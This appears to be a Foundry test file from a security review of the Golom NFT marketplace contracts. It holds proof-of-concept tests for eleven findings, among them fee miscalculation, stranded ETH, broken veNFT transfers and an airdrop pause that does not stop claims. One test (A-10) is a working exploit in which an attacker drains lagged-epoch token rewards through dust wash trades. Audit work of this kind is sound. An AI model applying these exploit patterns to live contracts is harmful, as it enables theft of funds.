// SPDX-License-Identifier: MIT
pragma solidity 0.8.11;
pragma experimental ABIEncoderV2;

import 'forge-std/Test.sol';
import {GolomTrader} from '../../contracts/core/GolomTrader.sol';
import {RewardDistributor} from '../../contracts/rewards/RewardDistributor.sol';
import {DummyRewardDistributor} from '../../contracts/rewards/DummyRewardDistributor.sol';
import {GolomToken} from '../../contracts/governance/GolomToken.sol';
import {GolomAidrop} from '../../contracts/rewards/GolomAirdrop.sol';
import {VoteEscrow} from '../../contracts/vote-escrow/VoteEscrowDelegation.sol';
import {WETH} from '../../contracts/test/WETH.sol';
import {ERC20Mock} from '../../contracts/test/ERC20Mock.sol';
import {ERC721Mock} from '../../contracts/test/ERC721Mock.sol';
import {ERC1155Mock} from '../../contracts/test/ERC1155Mock.sol';

contract GasHungryReceiver {
    uint256 public hits;
    receive() external payable {
        hits += 1; // SSTORE: needs more than the 2300 stipend
    }
}

contract MockTraderDomain {
    function eip712DomainHash() external pure returns (bytes32) {
        return keccak256('domain');
    }
}

contract ReviewABase is Test {
    address constant WETH_ADDR = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    uint256 constant START = 1659211200;

    GolomTrader trader;
    address gov = address(0x60);

    function _etchWeth() internal {
        WETH w = new WETH();
        vm.etch(WETH_ADDR, address(w).code);
    }

    function _hashPayment(GolomTrader.Payment memory p) internal pure returns (bytes32) {
        return keccak256(abi.encode(keccak256('payment(uint256 paymentAmt,address paymentAddress)'), p.paymentAmt, p.paymentAddress));
    }

    function _structHash(GolomTrader.Order memory o) internal pure returns (bytes32) {
        uint256[2] memory extra = [o.nonce, o.deadline];
        return keccak256(
            abi.encode(
                keccak256(
                    'order(address collection,uint256 tokenId,address signer,uint256 orderType,uint256 totalAmt,payment exchange,payment prePayment,bool isERC721,uint256 tokenAmt,uint256 refererrAmt,bytes32 root,address reservedAddress,uint256 nonce,uint256 deadline)payment(uint256 paymentAmt,address paymentAddress)'
                ),
                o.collection,
                o.tokenId,
                o.signer,
                o.orderType,
                o.totalAmt,
                _hashPayment(o.exchange),
                _hashPayment(o.prePayment),
                o.isERC721,
                o.tokenAmt,
                o.refererrAmt,
                o.root,
                o.reservedAddress,
                extra
            )
        );
    }

    function _sign(GolomTrader.Order memory o, uint256 pk) internal view {
        bytes32 h = keccak256(abi.encodePacked('\x19\x01', trader.EIP712_DOMAIN_TYPEHASH(), _structHash(o)));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, h);
        o.v = v;
        o.r = r;
        o.s = s;
    }

    function _baseOrder(address collection, uint256 tokenId, address signer, uint256 orderType, uint256 totalAmt, bool is721, uint256 tokenAmt)
        internal
        view
        returns (GolomTrader.Order memory o)
    {
        o.collection = collection;
        o.tokenId = tokenId;
        o.signer = signer;
        o.orderType = orderType;
        o.totalAmt = totalAmt;
        o.isERC721 = is721;
        o.tokenAmt = tokenAmt;
        o.deadline = block.timestamp + 1 days;
    }
}

/// Trader value flows with a dummy distributor (fee sink)
contract ReviewATrader is ReviewABase {
    DummyRewardDistributor dist;
    ERC721Mock nft;
    ERC1155Mock n1155;
    uint256 makerPk = 0xA11CE;
    address maker;
    address taker = address(0xB0B);

    function setUp() public {
        _etchWeth();
        trader = new GolomTrader(gov);
        dist = new DummyRewardDistributor(address(trader), gov);
        vm.prank(gov);
        trader.setDistributor(address(dist));
        nft = new ERC721Mock();
        n1155 = new ERC1155Mock();
        maker = vm.addr(makerPk);
    }

    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC1155Received.selector;
    }

    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata)
        external
        pure
        returns (bytes4)
    {
        return this.onERC1155BatchReceived.selector;
    }

    /// A-03: fillBid with amount > 1 charges the protocol fee amount^2 times in the seller payout;
    /// the difference is stranded in GolomTrader. Large amounts revert outright.
    function test_A03_settleBalances_fee_double_multiplied() public {
        // bidder (maker) holds WETH and approves the trader
        vm.deal(maker, 300 ether);
        vm.startPrank(maker);
        WETH(payable(WETH_ADDR)).deposit{value: 300 ether}();
        WETH(payable(WETH_ADDR)).approve(address(trader), type(uint256).max);
        vm.stopPrank();
        // seller (taker) holds 1155 SWORD tokens (id 3)
        n1155.safeTransferFrom(address(this), taker, 3, 1000, '');
        vm.prank(taker);
        n1155.setApprovalForAll(address(trader), true);

        GolomTrader.Order memory o = _baseOrder(address(n1155), 3, maker, 1, 1 ether, false, 1000);
        _sign(o, makerPk);
        GolomTrader.Payment memory p;

        uint256 before = taker.balance;
        vm.prank(taker);
        trader.fillBid(o, 2, address(0), p);
        uint256 got = taker.balance - before;
        // correct payout: 2 ether - 0.01 ether fee = 1.99 ether
        assertEq(got, 1.98 ether, 'seller underpaid by fee*(amount-1)');
        assertEq(address(trader).balance, 0.01 ether, 'ETH stranded in trader');
        assertEq(address(dist).balance, 0.01 ether);

        // amount 201 (fee 1.005 ether > 1 ether unit price) underflows although the order is valid
        vm.prank(taker);
        vm.expectRevert();
        trader.fillBid(o, 201, address(0), p);
    }

    /// A-04: fillAsk keeps any ETH sent above the price; no refund and no sweep function.
    function test_A04_fillAsk_excess_eth_stranded() public {
        uint256 id = nft.mint(maker);
        vm.prank(maker);
        nft.setApprovalForAll(address(trader), true);
        GolomTrader.Order memory o = _baseOrder(address(nft), id, maker, 0, 1 ether, true, 1);
        _sign(o, makerPk);
        GolomTrader.Payment memory p;
        vm.deal(taker, 2 ether);
        vm.prank(taker);
        trader.fillAsk{value: 1.5 ether}(o, 1, address(0), p, taker);
        assertEq(nft.ownerOf(id), taker);
        assertEq(taker.balance, 0.5 ether);
        assertEq(address(trader).balance, 0.5 ether, 'excess kept by trader');
    }

    /// A-05: payEther uses transfer (2300 gas); a royalty / exchange receiver that is a contract wallet
    /// makes every fill of the order revert.
    function test_A05_transfer_stipend_blocks_contract_receiver() public {
        GasHungryReceiver royalty = new GasHungryReceiver();
        uint256 id = nft.mint(maker);
        vm.prank(maker);
        nft.setApprovalForAll(address(trader), true);
        GolomTrader.Order memory o = _baseOrder(address(nft), id, maker, 0, 1 ether, true, 1);
        o.prePayment = GolomTrader.Payment(0.05 ether, address(royalty));
        _sign(o, makerPk);
        GolomTrader.Payment memory p;
        vm.deal(taker, 1 ether);
        vm.prank(taker);
        vm.expectRevert();
        trader.fillAsk{value: 1 ether}(o, 1, address(0), p, taker);
        // the same receiver accepts ETH through a normal call
        (bool ok, ) = address(royalty).call{value: 0.05 ether}('');
        assertTrue(ok);
    }
}

/// RewardDistributor flows with the real trader and token
contract ReviewARewards is ReviewABase {
    RewardDistributor rd;
    GolomToken gol;
    ERC721Mock nft;
    uint256 attackerPk = 0xBAD;
    address attacker;

    function setUp() public {
        _etchWeth();
        vm.warp(START - 10);
        trader = new GolomTrader(gov);
        gol = new GolomToken(gov);
        rd = new RewardDistributor(WETH_ADDR, address(trader), address(gol), gov);
        vm.startPrank(gov);
        trader.setDistributor(address(rd));
        gol.setMinter(address(rd));
        gol.executeSetMinter();
        gol.mintGenesisReward(address(rd));
        vm.stopPrank();
        nft = new ERC721Mock();
        attacker = vm.addr(attackerPk);
    }

    /// A-06: addVoteEscrow can never set the vote escrow: while ve == 0 it copies pendingVoteEscrow (0).
    function test_A06_addVoteEscrow_never_sets_ve() public {
        address veAddr = address(0x7E);
        vm.startPrank(gov);
        rd.addVoteEscrow(veAddr);
        assertEq(address(rd.ve()), address(0));
        rd.addVoteEscrow(veAddr);
        assertEq(address(rd.ve()), address(0));
        vm.warp(block.timestamp + 2 days);
        rd.executeAddVoteEscrow();
        vm.stopPrank();
        assertEq(address(rd.ve()), address(0), 've stays unset forever');
        assertEq(rd.pendingVoteEscrow(), address(0));

        // staker ETH fees still accumulate as WETH but cannot be claimed
        vm.deal(address(trader), 2 ether);
        vm.warp(START + 1);
        vm.prank(address(trader));
        (bool ok, ) = address(rd).call{value: 1 ether}('');
        assertTrue(ok);
        vm.prank(address(trader));
        rd.addFee([address(1), address(2)], 1 ether);
        vm.warp(START + 1 days + 1);
        vm.prank(address(trader));
        rd.addFee([address(1), address(2)], 0);
        assertEq(WETH(payable(WETH_ADDR)).balanceOf(address(rd)), 1 ether);
        uint256[] memory ids = new uint256[](1);
        ids[0] = 1;
        uint256[] memory eps = new uint256[](1);
        eps[0] = 1;
        vm.expectRevert(bytes(' VE not added yet'));
        rd.multiStakerClaim(ids, eps);
    }

    /// A-10: once epochs lag the wall clock (any day without a trade, or deployment after the hard-coded
    /// startTime), one wash trader with a 1 wei fee per epoch collects the whole trader and exchange
    /// emission of every lagged epoch in a single block.
    function test_A10_lagged_epochs_captured_by_dust_wash_trades() public {
        vm.warp(START + 10 days + 1); // 10 days without trades
        vm.prank(attacker);
        nft.setApprovalForAll(address(trader), true);
        address sink = address(0xCAFE);
        vm.deal(sink, 1 ether);
        uint256 n = 10;
        for (uint256 i = 0; i < n; i++) {
            uint256 id = nft.mint(attacker);
            GolomTrader.Order memory o = _baseOrder(address(nft), id, attacker, 0, 200, true, 1); // fee = 1 wei
            o.exchange = GolomTrader.Payment(0, attacker);
            _sign(o, attackerPk);
            GolomTrader.Payment memory p;
            vm.prank(sink);
            trader.fillAsk{value: 200}(o, 1, address(0), p, sink);
        }
        assertEq(rd.epoch(), n, 'n epochs opened in one block');
        uint256[] memory eps = new uint256[](n - 1);
        uint256 expected;
        for (uint256 i = 0; i < n - 1; i++) {
            eps[i] = i + 1;
            expected += rd.rewardTrader(i + 1) + rd.rewardExchange(i + 1);
        }
        rd.traderClaim(attacker, eps);
        rd.exchangeClaim(attacker, eps);
        assertEq(gol.balanceOf(attacker), expected);
        // ~ 9 days of trader + exchange emission (600k/day) for 9 wei of fees
        assertGt(gol.balanceOf(attacker), 5_000_000 ether);
    }

    /// A-09: after the GOL supply passes 1B, addFee returns early: the fee ETH the trader has already
    /// sent stays in RewardDistributor with no record, and the last open epoch is never closed, so its
    /// fees and rewards can never be claimed.
    function test_A09_fees_stranded_after_supply_cap() public {
        vm.prank(gov);
        gol.mintAirdrop(address(0xA1));
        vm.warp(START + 1);
        uint256 i;
        while (gol.totalSupply() <= 1_000_000_000 ether) {
            vm.prank(address(trader));
            rd.addFee([address(1), address(2)], 0);
            vm.warp(block.timestamp + 1 days);
            i++;
        }
        uint256 lastEpoch = rd.epoch();
        // a trade sends 1 ether fee then calls addFee
        vm.deal(address(trader), 1 ether);
        vm.prank(address(trader));
        (bool ok, ) = address(rd).call{value: 1 ether}('');
        assertTrue(ok);
        vm.prank(address(trader));
        rd.addFee([address(3), address(4)], 1 ether);
        assertEq(rd.epoch(), lastEpoch, 'epoch frozen');
        assertEq(rd.feesTrader(address(3), lastEpoch), 0, 'fee not recorded');
        assertEq(address(rd).balance, 1 ether, 'ETH stranded, never wrapped');
        // the last open epoch can never be claimed
        uint256[] memory eps = new uint256[](1);
        eps[0] = lastEpoch;
        vm.expectRevert();
        rd.traderClaim(address(1), eps);
    }
}

/// VoteEscrow value flows
contract ReviewAVe is Test {
    VoteEscrow ve;
    ERC20Mock tok;
    address alice = address(0xA11);
    address bob = address(0xB0B);

    function setUp() public {
        vm.warp(1700000000);
        tok = new ERC20Mock();
        ve = new VoteEscrow(address(tok));
        tok.transfer(alice, 1000 ether);
        vm.prank(alice);
        tok.approve(address(ve), type(uint256).max);
    }

    /// A-01: every veNFT transfer reverts: _transferFrom calls this.removeDelegation, whose owner check
    /// sees the VoteEscrow contract as msg.sender.
    function test_A01_veNFT_transfer_always_reverts() public {
        vm.prank(alice);
        uint256 id = ve.create_lock(100 ether, 52 weeks);
        vm.prank(alice);
        vm.expectRevert(bytes('VEDelegation: Not allowed'));
        ve.transferFrom(alice, bob, id);
        vm.prank(alice);
        vm.expectRevert(bytes('VEDelegation: Not allowed'));
        ve.safeTransferFrom(alice, bob, id);
        // approved operator (e.g. GolomTrader filling an ask) fails the same way
        vm.prank(alice);
        ve.setApprovalForAll(bob, true);
        vm.prank(bob);
        vm.expectRevert(bytes('VEDelegation: Not allowed'));
        ve.transferFrom(alice, bob, id);
        assertEq(ve.ownerOf(id), alice);
    }

    /// A-02: the first delegation to any token reverts (nCheckpoints - 1 underflow in _writeCheckpoint),
    /// so delegated votes are always 0.
    function test_A02_first_delegate_reverts() public {
        vm.startPrank(alice);
        uint256 a = ve.create_lock(100 ether, 52 weeks);
        uint256 b = ve.create_lock(100 ether, 52 weeks);
        vm.expectRevert(stdError.arithmeticError);
        ve.delegate(a, b);
        vm.expectRevert(stdError.arithmeticError);
        ve.delegate(a, a);
        vm.expectRevert(stdError.arithmeticError);
        ve.removeDelegation(a);
        vm.stopPrank();
        vm.roll(block.number + 5);
        assertEq(ve.getPriorVotes(b, block.number - 1), 0);
        assertGt(ve.balanceOfNFT(a), 0);
    }

    /// A-08: an approved operator cannot withdraw or merge: _burn removes the token from msg.sender.
    function test_A08_approved_operator_withdraw_reverts() public {
        vm.startPrank(alice);
        uint256 a = ve.create_lock(100 ether, 2 weeks);
        uint256 b = ve.create_lock(100 ether, 2 weeks);
        ve.setApprovalForAll(bob, true);
        vm.stopPrank();
        vm.prank(bob);
        vm.expectRevert(stdError.assertionError);
        ve.merge(a, b);
        vm.warp(block.timestamp + 3 weeks);
        vm.prank(bob);
        vm.expectRevert(stdError.assertionError);
        ve.withdraw(a);
        // owner can
        vm.prank(alice);
        ve.withdraw(a);
    }
}

/// Airdrop flows
contract ReviewAAirdrop is Test {
    ERC20Mock tok;
    address user = address(0x5E5);

    /// A-07: GolomAidrop cannot be deployed against GolomTrader: the constructor calls eip712DomainHash(),
    /// which GolomTrader does not have (its fallback returns no data).
    function test_A07_airdrop_constructor_reverts_with_real_trader() public {
        tok = new ERC20Mock();
        GolomTrader t = new GolomTrader(address(this));
        vm.expectRevert();
        new GolomAidrop(block.timestamp + 10 days, 1000 ether, address(tok), address(t), address(0xE), address(0x7E));
    }

    /// A-11: pauseAirdrop does not stop claims (claim has no whenNotPaused), and the 90% forfeited by an
    /// unlocked claim has no withdrawal path.
    function test_A11_pause_does_not_stop_claim() public {
        tok = new ERC20Mock();
        MockTraderDomain t = new MockTraderDomain();
        GolomAidrop ad = new GolomAidrop(block.timestamp + 10 days, 1000 ether, address(tok), address(t), address(0xE), address(0x7E));
        tok.transfer(address(ad), 1000 ether);
        bytes32 leaf = keccak256(abi.encodePacked(user, uint256(1000 ether)));
        ad.setMerkleRoot(leaf);
        ad.pauseAirdrop();
        assertTrue(ad.paused());
        bytes32[] memory proof = new bytes32[](0);
        vm.prank(user);
        ad.claim(1000 ether, proof, false);
        assertTrue(ad.hasClaimed(user));
        assertEq(tok.balanceOf(user), 100 ether);
        assertEq(tok.balanceOf(address(ad)), 900 ether, '90% left with no withdraw function');
    }
}
